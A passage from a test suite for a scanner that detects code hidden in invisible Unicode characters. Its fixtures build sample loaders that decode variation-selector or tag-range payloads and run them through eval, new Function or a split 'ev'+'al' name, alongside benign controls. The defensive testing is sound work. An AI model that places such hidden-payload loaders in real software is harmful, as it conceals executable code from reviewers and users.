        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'live-decoder.js'
      );

      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('critical');
      expect(stego002[0].message).toContain('execution sink');
    });

    it('escalates to critical through the Function constructor, not only through eval', async () => {
      // hasExecutionSink is a disjunction of two regexes and every other corroboration
      // test in this file reaches it through the `eval(` arm, so the `Function(` arm
      // shipped with no coverage at all. This pins the second arm on its own: the
      // fixture contains no `eval(` anywhere, so a pass cannot be explained by the arm
      // the other tests already exercise.
      const content = [
        'function decode(input) {',
        '  const result = [];',
        '  for (let i = 0; i < input.length; i++) {',
        '    const cp = input.codePointAt(i);',
        '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
        '  }',
        '  return String.fromCharCode(...result);',
        '}',
        'new Function(decode(process.argv[2]))();',
      ].join('\n');
      // Fixture integrity: the OTHER arm must be absent, or this measures nothing new.
      expect(content).not.toMatch(/(?:^|[^\w.$])eval\s*\(/);
      expect(content).toContain('.codePointAt(');
      expect(content).toMatch(/0xFE0/);
      await fs.writeFile(path.join(tempDir, 'fn-ctor-decoder.js'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'fn-ctor-decoder.js'
      );

      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('critical');
      expect(stego002[0].message).toContain('execution sink');
    });

    it('escalates to critical when the invisible payload is present in the same file', async () => {
      // U+FE00 written into the file as raw bytes, so UNICODE-STEGO-001 fires here
      // too: the decoder and the payload it would decode are in the same place.
      const content = Buffer.concat([
        Buffer.from(
          [
            'function decode(input) {',
            '  const result = [];',
            '  for (let i = 0; i < input.length; i++) {',
            '    const cp = input.codePointAt(i);',
            '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
            '  }',
            '  return String.fromCharCode(...result);',
            '}',
            'const payload = "seed',
          ].join('\n')
        ),
        Buffer.from([0xEF, 0xB8, 0x80]), // U+FE00 VARIATION SELECTOR-1
        Buffer.from('";\nmodule.exports = decode(payload);\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'payload-carrier.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'payload-carrier.js'
      );
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'payload-carrier.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('critical');
      // The corroborator is the variation-selector/tag payload the decoder shape
      // actually consumes, named precisely — a lone zero-width char does not lift
      // this finding (see the payload-class defence-negative below).
      expect(stego002[0].message).toContain('variation-selector or tag-character payload');
    });

    it('reports the earlier of the two signals, not the first .codePointAt', async () => {
      // The range literal that discriminates the finding usually sits in a table
      // above the loop that reads it. Reporting the first .codePointAt sent readers
      // past the line that actually caused the finding.
      const content = [
        'const VS_LOW = 0xFE00;', // line 1: the discriminating literal
        'const VS_HIGH = 0xFE0F;',
        'function decode(input) {',
        '  const out = [];',
        '  for (const ch of input) {',
        '    const cp = ch.codePointAt(0);', // line 6: the first codePointAt
        '    if (cp >= VS_LOW && cp <= VS_HIGH) out.push(cp - VS_LOW);',
        '  }',
        '  return String.fromCodePoint(...out);',
        '}',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'table-first.js'), content);

      const findings = await scanForUnicodeStego();
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'table-first.js'
      );

      expect(stego002.length).toBe(1);
      expect(stego002[0].line).toBe(1);
      expect(stego002[0].message).toContain('range literal at line 1');
      expect(stego002[0].message).toContain('.codePointAt at line 6');
    });

    it('is still corroborated by a presentation selector after an emoji that 001 no longer reports', async () => {
      // U+2B50 U+FE0F (star) is a legitimate emoji, so UNICODE-STEGO-001 says
      // nothing about it. A decoder in the same file can still read the
      // FE0E/FE0F choice after each emoji as a bit, so the selector remains the
      // payload that lifts this finding to CRITICAL, as it did before emoji
      // selectors were exempted from 001.
      const content = [
        'const s = "\u{2B50}\u{FE0F}";',
        'function decode(input) {',
        '  const result = [];',
        '  for (let i = 0; i < input.length; i++) {',
        '    const cp = input.codePointAt(i);',
        '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
        '  }',
        '  return String.fromCharCode(...result);',
        '}',
        'module.exports = decode(s);',
        '',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'decode.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'decode.js'
      );
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'decode.js'
      );

      expect(stego001).toEqual([]);
      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('critical');
      expect(stego002[0].message).toContain('presentation selector after an emoji');
    });

    it('is still corroborated by, and 001 still reports, U+FE0E after digits in a bit-mapping loader', async () => {
      const content = [
        'const bits = "0\u{FE0F}0\u{FE0E}0\u{FE0F}0\u{FE0F}0\u{FE0E}0\u{FE0F}0\u{FE0E}0\u{FE0E}";',
        'let out = "";',
        'for (let i = 0; i < bits.length; i++) {',
        '  const cp = bits.codePointAt(i);',
        '  if (cp >= 0xFE00 && cp <= 0xFE0F) out += cp === 0xFE0E ? "1" : "0";',
        '}',
        'globalThis["ev" + "al"](out);',
        '',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'loader.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'loader.js'
      );
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'loader.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego001[0].severity).toBe('critical');
      expect(stego001[0].message).toContain('variation selectors');
      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('critical');
    });
  });

  /**
   * Every case below reconstitutes a tag-range payload and passes it to `eval`, and
   * every one of them was reported CRITICAL by 0.27.0 and by this build. Between the
   * two, commit 963ddea gated the finding on `String.from(CodePoint|CharCode)\s*\(`
   * and every case below reported NOTHING AT ALL. That gate is reverted, and these
   * exist so it cannot return without turning this file red.
   *
   * Red-proof target is 963ddea, NOT the base release: against the base these pass
   * (the base fires on everything in this shape), so a base red-proof would prove
   * nothing here. Stated rather than implied, because a blanket red-proof claim was
   * made in this file once and was false.
   *
   * The list is deliberately longer than the three spellings that were first noticed.
   * A gap list naming only the spellings someone happened to try is a gap list that
   * gets rediscovered.
   */
  describe('UNICODE-STEGO-002: reconstitution spelling does not gate the finding', () => {
    for (const [label, rebuildLine] of SPELLINGS) {
      it(`still detects a decoder that reconstitutes via ${label}`, async () => {
        const content = [...READER, rebuildLine, '}', 'eval(extract(process.argv[2]));'].join('\n');
        const fixtureName = `decoder-${label}.js`;

        // Fixture integrity. Both tokens the check reads must be present, or this
        // stops measuring the gate and starts measuring the candidate test.
        expect(content).toContain('.codePointAt(');
        expect(content).toMatch(/0xE010/);
        // And the filename must not carry an old exemption keyword, so a pass can
        // never be explained by the path regex that used to exist.
        expect(fixtureName).not.toMatch(/analyz|detect|scan|check|inspect|enhanc|stego/i);

        await fs.writeFile(path.join(tempDir, fixtureName), content);

        const findings = await scanForUnicodeStego();
        const stego002 = findings.filter(
          (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === fixtureName
        );

        expect(stego002.length).toBe(1);
        // Corroborated by the eval sink, so this is the top severity, not a lead.
        expect(stego002[0].severity).toBe('critical');
        expect(stego002[0].message).toContain('execution sink');
      });
    }

    it('pins that the reverted gate would have silenced every one of these', () => {
      // The exact predicate 963ddea used, kept as data so this is measured against the
      // real regex rather than asserted from memory. I first wrote 7 here from memory
      // and the suite corrected me to 10, which is the whole argument in miniature:
      // nobody can enumerate the spellings of an expression by eye.
      const REVERTED_GATE = /String\.from(?:CodePoint|CharCode)\s*\(/;
      const silenced = SPELLINGS.filter(([, line]) => !REVERTED_GATE.test(line));
      expect(silenced.length).toBe(10);
      expect(silenced.length).toBe(SPELLINGS.length);

      // Non-vacuity control. If the gate regex were simply broken and matched nothing,
      // the assertion above would pass for the wrong reason. The canonical spelling
      // MUST match it, or this test is measuring nothing.
      expect(REVERTED_GATE.test('  return String.fromCodePoint(...out);')).toBe(true);
      expect(REVERTED_GATE.test('  return String.fromCharCode(...out);')).toBe(true);
    });

    // #475 — the invisible corroborator fired on ANY invisible char, so a lone
    // zero-width char (U+200B) lifted a decoder shape to CRITICAL. That is not the
    // payload this shape reconstitutes (its range is FE0x / E01xx), and one benign
    // use of a zero-width char is escaping a `**/` inside a JSDoc so the block
    // comment does not close. Corroboration now requires a variation-selector or
    // tag-character payload; a file whose only invisible is a lone zero-width
    // escape, with no sink and no VS/tag payload, is a MEDIUM lead. UNICODE-STEGO-001
    // still reports the zero-width char on its own (a HIGH lead; `.hmaignore` is the
    // place to waive a known-benign comment escape).
    it('does not escalate on a decoder shape whose only invisible is a lone zero-width char', async () => {
      const content = Buffer.concat([
        Buffer.from(
          [
            'function decode(input) {',
            '  const out = [];',
            '  for (let i = 0; i < input.length; i++) {',
            '    const cp = input.codePointAt(i);',
            '    if (cp >= 0xFE00 && cp <= 0xFE0F) { out.push(cp - 0xFE00); }',
            '  }',
            '  return String.fromCharCode(...out);',
            '}',
            'const note = "see the ',
          ].join('\n')
        ),
        Buffer.from([0xE2, 0x80, 0x8B]), // U+200B, the only invisible char; no VS/tag payload
        Buffer.from(' docs";\nmodule.exports = decode;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'zw-only-shape.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'zw-only-shape.js'
      );
      const stego002 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'zw-only-shape.js'
      );

      expect(stego001.length).toBe(1);
      expect(stego001[0].severity).toBe('high');
      expect(stego002.length).toBe(1);
      expect(stego002[0].severity).toBe('medium');
      expect(['critical', 'high']).not.toContain(stego002[0].severity);
    });
  });

  /**
   * #467: the range literal is matched by VALUE, not by spelling. A literal counts
   * when its value lies in U+FE00-FE0F or U+E0100-E01FF (#959 moved the end from
   * U+E01EF to the end UNICODE-STEGO-001 reports), written in hex, decimal,
   * `0o` or `0b`, numeric separators allowed. A hex literal counts wherever it
   * appears, as before; any other spelling counts only as an operand of a
   * comparison (`<` `<=` `>` `>=` `==` `===` `!=` `!==`), because decimal range
   * tables are common and are not decoders. The `.codePointAt(` requirement, the
   * corroborators and both severities are unchanged.
   *
   * Red-proof: the decimal rewrites below report nothing against a build that reads
   * the hex spelling only, so every positive case in the spelling-invariance table,
   * and the decimal sanitiser, fails there. The false-positive controls are not
   * red-proofs: their scan results are the same on that build. They pin that the
   * change did not widen past the comparison operand.
   */
  describe('UNICODE-STEGO-002: the range literal is matched by value, not spelling', () => {
    // A mechanical rewrite, so the decimal twin differs from its hex fixture in
    // spelling and nothing else.
    const toDecimal = (text: string): string =>
      text.replace(/0x([0-9a-fA-F]+)/g, (_match, digits: string) => String(parseInt(digits, 16)));
    const toDecimalBytes = (content: string | Buffer): string | Buffer =>
      typeof content === 'string'
        ? toDecimal(content)
        // latin1 maps every byte to one char and back, so the raw invisible
        // codepoints in a payload fixture survive the rewrite byte for byte.
        : Buffer.from(toDecimal(content.toString('latin1')), 'latin1');

    describe('hasStegoRangeLiteral', () => {
      it('accepts every spelling of an in-range value as a comparison operand', () => {
        for (const line of [
          'if (cp >= 65024) {}',
          'if (cp <= 65039) {}',
          'if (cp >= 917760 && cp <= 917999) {}',
          'if (cp >= 917_760) {}',
          'if (cp >= 917760n) {}',
          'if (cp >= 0o177000) {}', // 65024
          'if (cp >= 0O3400400) {}', // 917760
          'if (cp >= 0b1111_1110_0000_0000) {}', // 65024
          'if (cp >= 0xE_0100) {}',
          'if (cp >= 0XFE00) {}',
          'if (cp >= 0xFe0F) {}',
          'if (65024 <= cp) {}',
          'if 65024 <= cp <= 65039:',
          'if (cp<65039) {}',
          'if (cp > 65024) {}',
          'if (cp == 65024) {}',
          'if (cp === 65024) {}',
          'if (cp != 65024) {}',
          'if (cp !== 65024) {}',
          'if (65024 === cp) {}',
          'if (65024 !== cp) {}',
        ]) {
          expect(hasStegoRangeLiteral(line), line).toBe(true);
        }
      });

      it('accepts a hex literal wherever it appears, as the hex-only pattern did', () => {
        for (const line of [
          'const VS_LOW = 0xFE00;',
          '  [0xe0100, 0xe01ef], // DI: VARIATION SELECTOR-17 to -256',
          'out.push(cp - 0xE0100);',
        ]) {
          expect(hasStegoRangeLiteral(line), line).toBe(true);
        }
      });

      it('does not accept a non-hex spelling outside a comparison', () => {
        for (const line of [
          'out.push(cp - 917760);',
          '  [65024, 65039, 0],',
          'const VS_LOW = 65024;',
          'x = 65024;',
          'x << 65024;',
          'x >>= 65024;',
          'x >>> 65024;',
          '65024 >> 1;',
          '65024 << 1;',
          'const f = () => 65024;',
          'range(65024, 65040)',
          'const VS_LOW = 0o177000;',
        ]) {
          expect(hasStegoRangeLiteral(line), line).toBe(false);
        }
      });

      /**
       * #959: UNICODE-STEGO-001 reports U+E0100-E01FF, so a decoder bounded at
       * the end of what it reports (`cp <= 0xE01FF`) holds a range literal. The
       * test stopped at U+E01EF and did not count that line.
       */
      it('accepts a literal in U+E01F0-E01FF, the unassigned end of the range UNICODE-STEGO-001 reports', () => {
        for (const line of [
          'if (cp <= 0xE01FF) out.push(cp);',
          'if (cp >= 0xE01F0) {}',
          'const LAST = 0xE01FF;',
          'if (cp <= 918015) {}', // 0xE01FF
          'if (cp < 918000) {}', // 0xE01F0
          'if (cp < 0xE01F0) {}',
          'if (cp <= 0o3400777) {}', // 0xE01FF
        ]) {
          expect(hasStegoRangeLiteral(line), line).toBe(true);
        }
      });

      it('does not accept a value outside the two ranges, in any spelling', () => {
        for (const line of [
          'if (cp >= 65023) {}',
          'if (cp < 65040) {}',
          'if (cp >= 917759) {}',
          'if (cp < 918016) {}', // 0xE0200
          'if (cp < 0xFE10) {}',
          'if (cp < 0xE0200) {}',
          'const n = 0xE0200;',
          'const big = 0xFE0F12;',
          'if (cp >= 065024) {}', // sloppy-mode octal 27156, not 65024
          'if (cp >= x65024) {}',
          'if (cp >= 65024.5) {}',
          'if (cp >= 1_65024) {}',
        ]) {
          expect(hasStegoRangeLiteral(line), line).toBe(false);
        }
      });
    });

    // Every existing STEGO-002 hex fixture whose in-range literal is a comparison
    // operand, copied verbatim, with the severity its hex spelling gets today.
    const decoderBody = (rangeLine: string, rebuild: string, tail: string[] = []): string =>
      [
        'function decode(input) {',
        '  const result = [];',
        '  for (let i = 0; i < input.length; i++) {',
        '    const cp = input.codePointAt(i);',
        rangeLine,
        '  }',
        rebuild,
        '}',
        ...tail,
      ].join('\n');
    const INVARIANCE: Array<{ name: string; content: string | Buffer; severity: 'critical' | 'medium' | null }> = [
      {
        name: 'decoder.js',
        content: decoderBody(
          '    if (cp >= 0xFE00 && cp <= 0xFE0F) {\n      result.push(cp - 0xFE00);\n    }',
          '  return String.fromCharCode(...result);'
        ),
        severity: 'medium',
      },
      {
        name: 'decoder-tags.ts',
        content: [
          'function decode(s) {',
          '  const out = [];',
          '  for (let i = 0; i < s.length; i++) {',
          '    const cp = s.codePointAt(i);',
          '    if (cp >= 0xE0100) { out.push(cp - 0xE0100); }',
          '  }',
          '  return String.fromCodePoint(...out);',
          '}',
        ].join('\n'),
        severity: 'medium',
      },
      {
        name: 'tag-range-reader.ts',
        content: [
          'function classify(s) {',
          '  for (let i = 0; i < s.length; i++) {',
          '    const cp = s.codePointAt(i);',
          '    if (cp >= 0xE0100) { return cp; }',
          '  }',
          '}',
        ].join('\n'),
        severity: 'medium',
      },
      {
        name: 'safe-codepoint.js',
        content: [
          'function getCodePoint(str) {',
          '  return str.codePointAt(0);',
          '}',
          'console.log(getCodePoint("A")); // 65 = 0x41',
        ].join('\n'),
        severity: null,
      },
      {
        name: 'util-helper.ts',
        content: [
          'export function findHiddenCodepoints(source: string): number[] {',
          '  const hits: number[] = [];',
          '  for (let i = 0; i < source.length; i++) {',
          '    const cp = source.codePointAt(i)!;',
          '    if (cp >= 0xFE00 && cp <= 0xFE0F) hits.push(cp);',
          '    if (cp >= 0xE0100 && cp <= 0xE01EF) hits.push(cp);',
          '  }',
          '  return hits;',
          '}',
        ].join('\n'),
        severity: 'medium',
      },
      {
        name: 'live-decoder.js',
        content: decoderBody(
          '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
          '  return String.fromCharCode(...result);',
          ['eval(decode(process.argv[2]));']
        ),
        severity: 'critical',
      },
      {
        name: 'fn-ctor-decoder.js',
        content: decoderBody(
          '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
          '  return String.fromCharCode(...result);',
          ['new Function(decode(process.argv[2]))();']
        ),
        severity: 'critical',
      },
      {
        name: 'payload-carrier.js',
        content: Buffer.concat([
          Buffer.from(
            decoderBody(
              '    if (cp >= 0xFE00 && cp <= 0xFE0F) { result.push(cp - 0xFE00); }',
              '  return String.fromCharCode(...result);',
              ['const payload = "seed']
            )
          ),
          Buffer.from([0xEF, 0xB8, 0x80]), // U+FE00 VARIATION SELECTOR-1
          Buffer.from('";\nmodule.exports = decode(payload);\n'),
        ]),
        severity: 'critical',
      },
      {
        name: 'zw-only-shape.js',
        content: Buffer.concat([
          Buffer.from(
            [
              'function decode(input) {',
              '  const out = [];',
              '  for (let i = 0; i < input.length; i++) {',
              '    const cp = input.codePointAt(i);',
              '    if (cp >= 0xFE00 && cp <= 0xFE0F) { out.push(cp - 0xFE00); }',
              '  }',
              '  return String.fromCharCode(...out);',
              '}',
              'const note = "see the ',
            ].join('\n')
          ),
          Buffer.from([0xE2, 0x80, 0x8B]), // U+200B, the only invisible char
          Buffer.from(' docs";\nmodule.exports = decode;\n'),
        ]),
        severity: 'medium',
      },
      ...SPELLINGS.map(([label, rebuildLine]) => ({
        name: `decoder-${label}.js`,
        content: [...READER, rebuildLine, '}', 'eval(extract(process.argv[2]));'].join('\n'),
        severity: 'critical' as const,
      })),
    ];

    for (const { name, content, severity } of INVARIANCE) {
      it(`grades ${name} rewritten in decimal exactly as its hex spelling`, async () => {
        const decimalContent = toDecimalBytes(content);
        const decimalName = `decimal-${name}`;
        // Fixture integrity: the rewrite changed the spelling and left no hex.
        expect(decimalContent.toString()).not.toBe(content.toString());
        expect(decimalContent.toString()).not.toMatch(/0x/i);
        await fs.writeFile(path.join(tempDir, name), content);
        await fs.writeFile(path.join(tempDir, decimalName), decimalContent);

        const findings = await scanForUnicodeStego();
        const hex = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === name);
        const decimal = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === decimalName);

        expect(hex.map((f) => f.severity)).toEqual(severity === null ? [] : [severity]);
        expect(decimal.map((f) => f.severity)).toEqual(hex.map((f) => f.severity));
        expect(decimal.map((f) => f.line)).toEqual(hex.map((f) => f.line));
      });
    }

    // Three existing hex fixtures hold their in-range literal OUTSIDE a comparison:
    // log-safe.mjs and logger.js in a table or a constant, table-first.js in named
    // constants the comparison then reads. A hex literal counts anywhere, so each is
    // MEDIUM; a decimal one counts only as a comparison operand, so their decimal
    // twins raise nothing. That is the boundary the operand rule draws, pinned here
    // rather than discovered: table-first.js in decimal IS a decoder the rule does
    // not see, because its comparison reads a name, not a literal.
    it('does not count a decimal literal outside a comparison, where a hex one still counts', async () => {
      const outsideComparison: Array<[string, string]> = [
        [
          'log-safe.mjs',
          [
            'const HAZARD_RANGES = [',
            '  [0xfe00, 0xfe0f], // DI: VARIATION SELECTOR-1 to -16',
            '  [0xe0100, 0xe01ef], // DI: VARIATION SELECTOR-17 to -256',
            '];',
            'export function safeLog(value) {',
            '  let out = "";',
            '  for (const ch of String(value ?? "")) {',
            '    const cp = ch.codePointAt(0);',
            '    out += HAZARD_RANGES.some(([lo, hi]) => cp >= lo && cp <= hi) ? "?" : ch;',
            '  }',
            '  return out;',
            '}',
          ].join('\n'),
        ],
        [
          'logger.js',
          [
            'export function formatWidth(str) {',
            '  return str.codePointAt(0);',
            '}',
            'const VARIATION_SELECTOR_START = 0xFE00;',
            'export { VARIATION_SELECTOR_START };',
          ].join('\n'),
        ],
        [
          'table-first.js',
          [
            'const VS_LOW = 0xFE00;',
            'const VS_HIGH = 0xFE0F;',
            'function decode(input) {',
            '  const out = [];',
            '  for (const ch of input) {',
            '    const cp = ch.codePointAt(0);',
            '    if (cp >= VS_LOW && cp <= VS_HIGH) out.push(cp - VS_LOW);',
            '  }',
            '  return String.fromCodePoint(...out);',
            '}',
          ].join('\n'),
        ],
      ];
      for (const [name, content] of outsideComparison) {
        await fs.writeFile(path.join(tempDir, name), content);
        await fs.writeFile(path.join(tempDir, `decimal-${name}`), toDecimal(content));
      }

      const findings = await scanForUnicodeStego();
      for (const [name] of outsideComparison) {
        const hex = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === name);
        const decimal = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === `decimal-${name}`);
        expect(hex.map((f) => f.severity), name).toEqual(['medium']);
        expect(decimal, `decimal-${name}`).toEqual([]);
      }
    });

    it('raises nothing on a decimal width table with no reconstitution and no sink', async () => {
      // A terminal-width lookup: the codepoint arrives as an argument, as it does
      // in the width tables real libraries ship, and is compared against decimal
      // bounds. Nothing is rebuilt and nothing is executed.
      const table = [
        'export function charWidth(cp) {',
        '  if (cp >= 65024 && cp <= 65039) return 0;',
        '  if (cp >= 917760 && cp <= 917999) return 0;',
        '  return 1;',
        '}',
      ].join('\n');
      // Fixture integrity: the bounds ARE range literals by value, so a pass is not
      // explained by the matcher missing them; and neither corroborator nor any
      // reconstitution is present.
      expect(hasStegoRangeLiteral('  if (cp >= 65024 && cp <= 65039) return 0;')).toBe(true);
      expect(table).not.toMatch(/(?:^|[^\w.$])(?:eval|(?:new\s+)?Function)\s*\(/);
      expect(table).not.toMatch(/String\.from(?:CodePoint|CharCode)/);
      await fs.writeFile(path.join(tempDir, 'char-width.js'), table);

      const findings = await scanForUnicodeStego();
      expect(findings.filter((f) => f.file === 'char-width.js')).toEqual([]);
    });

    it('raises nothing on a decimal range table read by .codePointAt', async () => {
      // The false-positive class the operand rule exists for: an east-asian-width
      // style table of decimal [start, end, width] rows in the same file as the
      // `.codePointAt(` that feeds it.
      const content = [
        'const ZERO_WIDTH = [',
        '  [8203, 8205, 0],',
        '  [65024, 65039, 0],',
        '  [917760, 917999, 0],',
        '];',
        'export function width(ch) {',
        '  const cp = ch.codePointAt(0);',
        '  const row = ZERO_WIDTH.find(([lo, hi]) => cp >= lo && cp <= hi);',
        '  return row ? row[2] : 1;',
        '}',
      ].join('\n');
      await fs.writeFile(path.join(tempDir, 'width-table.js'), content);

      const findings = await scanForUnicodeStego();
      expect(findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'width-table.js')).toEqual([]);
    });

    it('grades a sanitiser that strips the range by decimal bounds MEDIUM, as its hex twin', async () => {
      const content = [
        'export function stripInvisible(text) {',
        '  let out = "";',
        '  for (const ch of text) {',
        '    const cp = ch.codePointAt(0);',
        '    if ((cp >= 65024 && cp <= 65039) || (cp >= 917760 && cp <= 917999)) continue;',
        '    out += ch;',
        '  }',
        '  return out;',
        '}',
      ].join('\n');
      const hexTwin = content
        .replace(/917760/g, '0xE0100')
        .replace(/917999/g, '0xE01EF')
        .replace(/65024/g, '0xFE00')
        .replace(/65039/g, '0xFE0F');
      expect(hexTwin).not.toBe(content);
      await fs.writeFile(path.join(tempDir, 'strip-decimal.js'), content);
      await fs.writeFile(path.join(tempDir, 'strip-hex.js'), hexTwin);

      const findings = await scanForUnicodeStego();
      const decimal = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'strip-decimal.js');
      const hex = findings.filter((f) => f.checkId === 'UNICODE-STEGO-002' && f.file === 'strip-hex.js');

      expect(hex.map((f) => f.severity)).toEqual(['medium']);
      expect(decimal.map((f) => f.severity)).toEqual(['medium']);
      expect(decimal[0].message).toContain('uncorroborated');
    });
  });

  describe('UNICODE-STEGO-003: Eval on Empty String', () => {
    it('detects eval() with invisible payload (few visible chars, many bytes)', async () => {
      // Build eval('') where the string has >100 invisible bytes but <5 visible chars
      const invisiblePayload: number[] = [];
      for (let i = 0; i < 40; i++) {
        // U+FE00 = EF B8 80 (3 bytes each, 40 * 3 = 120 bytes)
        invisiblePayload.push(0xEF, 0xB8, 0x80);
      }
      const content = Buffer.concat([
        Buffer.from("eval('"),
        Buffer.from(invisiblePayload),
        Buffer.from("');\n"),
      ]);
      await fs.writeFile(path.join(tempDir, 'eval-hidden.js'), content);

      const findings = await scanForUnicodeStego();
      const stego003 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-003');

      expect(stego003.length).toBeGreaterThanOrEqual(1);
      expect(stego003[0].severity).toBe('critical');
      expect(stego003[0].passed).toBe(false);
      expect(stego003[0].file).toBe('eval-hidden.js');
      expect(stego003[0].message).toMatch(/visible chars/);
    });

    it('detects Function() with invisible payload', async () => {
      const invisiblePayload: number[] = [];
      for (let i = 0; i < 40; i++) {
        invisiblePayload.push(0xEF, 0xB8, 0x80);
      }
      const content = Buffer.concat([
        Buffer.from("new Function('"),
        Buffer.from(invisiblePayload),
        Buffer.from("');\n"),
      ]);
      await fs.writeFile(path.join(tempDir, 'func-hidden.js'), content);

      const findings = await scanForUnicodeStego();
      const stego003 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-003' && f.file === 'func-hidden.js'
      );

      expect(stego003.length).toBeGreaterThanOrEqual(1);
    });

    /**
     * #959: UNICODE-STEGO-001 reports U+E0100-E01FF, and the visible-character
     * count skipped only up to U+E01EF, so a payload of the unassigned
     * U+E01F0-E01FF counted 30 visible characters and this check stayed silent.
     */
    it('counts U+E01F0-E01FF as invisible, the same as U+E0100-E01EF', async () => {
      const cases: Array<[string, number[]]> = [
        ['eval-e01f0.js', [0xF3, 0xA0, 0x87, 0xB0]], // U+E01F0
        ['eval-e01ff.js', [0xF3, 0xA0, 0x87, 0xBF]], // U+E01FF
        ['eval-e01ef.js', [0xF3, 0xA0, 0x87, 0xAF]], // U+E01EF, counted before #959
      ];
      for (const [file, bytes] of cases) {
        const payload: number[] = [];
        // 30 x 4 bytes = 120 bytes, above the 100-byte floor.
        for (let i = 0; i < 30; i++) payload.push(...bytes);
        await fs.writeFile(
          path.join(tempDir, file),
          Buffer.concat([Buffer.from('eval("'), Buffer.from(payload), Buffer.from('");\n')]),
        );
      }

      const findings = await scanForUnicodeStego();
      for (const [file] of cases) {
        const stego003 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-003' && f.file === file);
        expect(stego003, file).toHaveLength(1);
        expect(stego003[0].severity).toBe('critical');
        expect(stego003[0].message).toBe(`Found eval/Function with 0 visible chars but 120 bytes in ${file}`);
      }
    });

    /**
     * #999: UNICODE-STEGO-004 reports all of plane 14, so the unassigned
     * U+E0200-EFFFF is invisible here too.
     */
    it('counts U+E0200-EFFFF as invisible, the rest of plane 14', async () => {
      const cases: Array<[string, number[]]> = [
        ['eval-e0200.js', [0xF3, 0xA0, 0x88, 0x80]], // U+E0200
        ['eval-e1000.js', [0xF3, 0xA1, 0x80, 0x80]], // U+E1000
        ['eval-effff.js', [0xF3, 0xAF, 0xBF, 0xBF]], // U+EFFFF
      ];
      for (const [file, bytes] of cases) {
        const payload: number[] = [];
        for (let i = 0; i < 30; i++) payload.push(...bytes);
        await fs.writeFile(
          path.join(tempDir, file),
          Buffer.concat([Buffer.from('eval("'), Buffer.from(payload), Buffer.from('");\n')]),
        );
      }

      const findings = await scanForUnicodeStego();
      for (const [file] of cases) {
        const stego003 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-003' && f.file === file);
        expect(stego003, file).toHaveLength(1);
        expect(stego003[0].severity).toBe('critical');
        expect(stego003[0].message).toBe(`Found eval/Function with 0 visible chars but 120 bytes in ${file}`);
      }
    });

    it('still counts the first code point after plane 14 as visible', async () => {
      const payload: number[] = [];
      // U+F0000 = F3 B0 80 80, the first code point of plane 15.
      for (let i = 0; i < 30; i++) payload.push(0xF3, 0xB0, 0x80, 0x80);
      await fs.writeFile(
        path.join(tempDir, 'eval-f0000.js'),
        Buffer.concat([Buffer.from('eval("'), Buffer.from(payload), Buffer.from('");\n')]),
      );

      const findings = await scanForUnicodeStego();
      expect(
        findings.filter((f) => f.checkId === 'UNICODE-STEGO-003' && f.file === 'eval-f0000.js'),
      ).toHaveLength(0);
    });

    it('does not flag eval() with normal string content', async () => {
      const content = "eval('console.log(\"hello world\")');\n";
      await fs.writeFile(path.join(tempDir, 'safe-eval.js'), content);

      const findings = await scanForUnicodeStego();
      const stego003 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-003' && f.file === 'safe-eval.js'
      );

      expect(stego003.length).toBe(0);
    });
  });

  describe('UNICODE-STEGO-004: Tag Character Block Presence', () => {
    it('detects tag block characters (U+E0000-U+E00FF) not caught by 001', async () => {
      // U+E0001 = F3 A0 80 81 (in the tag block but NOT in U+E0100+ range)
      const content = Buffer.concat([
        Buffer.from('const z = "test'),
        Buffer.from([0xF3, 0xA0, 0x80, 0x81]), // U+E0001
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'tag-block.js'), content);

      const findings = await scanForUnicodeStego();
      const stego004 = findings.filter(
